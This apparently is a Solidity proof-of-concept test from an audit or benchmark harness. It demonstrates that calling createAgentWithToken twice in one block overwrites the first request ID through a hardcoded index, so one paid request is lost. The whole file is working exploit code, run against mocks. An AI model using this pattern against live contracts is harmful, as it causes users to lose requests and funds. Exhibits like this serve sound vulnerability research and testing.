// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L00_r1 is ExhibitHarness {
    address internal victim;
    bytes32 internal constant PID = bytes32(uint256(0x2723));
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant URL1 = "https://server1";
    string internal constant URL2 = "https://server2";

    function _setup() private {
        victim = vm.addr(0xA11CE);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(address(0xBEEF));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithToken(PID, PROPOSAL, address(0), URL1, address(mockToken));

        // Second request for same projectId/proposal, different serverURL, same tx/block.
        vm.prank(victim);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithToken.selector, PID, PROPOSAL, address(0), URL2, address(mockToken)
            )
        );
        assertTrue(ok, "second request did not succeed; overwrite not demonstrated");
        bytes32 req2 = abi.decode(ret, (bytes32));

        // Harmful outcome: hardcoded index 0 makes the second request overwrite the first.
        assertTrue(req2 == req1, "requestID not overwritten");

        // Only one of the two requests can be finalized; the other is lost.
        address worker = address(0xCAFE);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(PID, req1);
        vm.prank(worker);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, PID, req2)
        );
        assertFalse(ok2, "both requests finalized");
    }
}
